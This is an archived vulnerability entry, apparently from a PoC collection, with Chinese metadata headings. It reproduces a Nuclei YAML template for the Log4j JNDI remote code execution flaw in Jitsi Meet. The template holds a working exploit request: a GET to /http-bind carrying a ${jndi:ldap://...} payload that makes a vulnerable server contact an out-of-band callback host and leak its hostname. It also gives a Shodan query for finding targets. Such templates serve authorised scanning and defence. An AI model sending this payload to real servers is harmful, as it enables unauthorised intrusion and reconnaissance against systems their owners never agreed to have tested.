---
title: 'jitsi-meet-log4j-rce: Jitsi Meet - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Jitsi Meet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jitsi-meet-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/wpNfaxwSbf_E9n2CWZ8osoSyG1xkosxVTMwSX6dRjSSeZmQvGkOhMM0iT74Xoc6tkbAUiJQBx2-_xRVCA0fwxYZsrlVkNMBEnJ0ALIUDl2D-P8nRt_-YBb4
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jitsi-meet-log4j-rce.yaml
- https://github.com/jitsi/jitsi-videobridge/issues/1773
- https://s4e.io/tools/jitsi-meet-remote-code-execution
- https://github.com/jitsi/jitsi-videobridge/security/advisories/GHSA-9v3c-r7vg-gpxv
- https://github.com/jitsi/security-advisories/blob/master/advisories/JSA-2021-0004.md
- https://juejin.cn/post/7090447764303118344
- https://github.com/jitsi/jitsi/issues/754
---

# jitsi-meet-log4j-rce: Jitsi Meet - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wpNfaxwSbf_E9n2CWZ8osoSyG1xkosxVTMwSX6dRjSSeZmQvGkOhMM0iT74Xoc6tkbAUiJQBx2-_xRVCA0fwxYZsrlVkNMBEnJ0ALIUDl2D-P8nRt_-YBb4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jitsi Meet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jitsi Meet is susceptible to Log4j JNDI remote code execution. Jitsi is a collection of free and open-source multiplatform voice, video conferencing and instant messaging applications for the Web platforms.

## PoC

```yaml
id: jitsi-meet-log4j-rce

info:
  name: Jitsi Meet - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Jitsi Meet is susceptible to Log4j JNDI remote code execution. Jitsi is a collection of free and open-source multiplatform voice, video conferencing and instant messaging applications for the Web platforms.
  reference:
    - https://github.com/jitsi/security-advisories/blob/4e1ab58585a8a0593efccce77d5d0e22c5338605/advisories/JSA-2021-0004.md
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
  metadata:
    max-request: 1
    shodan-query: title:"Jitsi Meet"
  tags: cve,cve2021,rce,jndi,log4j,jitsi,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        GET /http-bind?room=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}} HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4b0a00483046022100980e099e06c95885cd063d56e9a1d561237da6118cb656d3ae0e3222944f60fc022100d895f9544aba68ad6f0a9800629f4f38d65fb76152e1befccb8fec63a34cef09:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jitsi-meet-log4j-rce-jitsi-meet-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_jitsi-meet-log4j-rce-jitsi-meet-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jitsi-meet-log4j-rce.yaml
- https://github.com/jitsi/jitsi-videobridge/issues/1773
- https://s4e.io/tools/jitsi-meet-remote-code-execution
- https://github.com/jitsi/jitsi-videobridge/security/advisories/GHSA-9v3c-r7vg-gpxv
- https://github.com/jitsi/security-advisories/blob/master/advisories/JSA-2021-0004.md
- https://juejin.cn/post/7090447764303118344
- https://github.com/jitsi/jitsi/issues/754
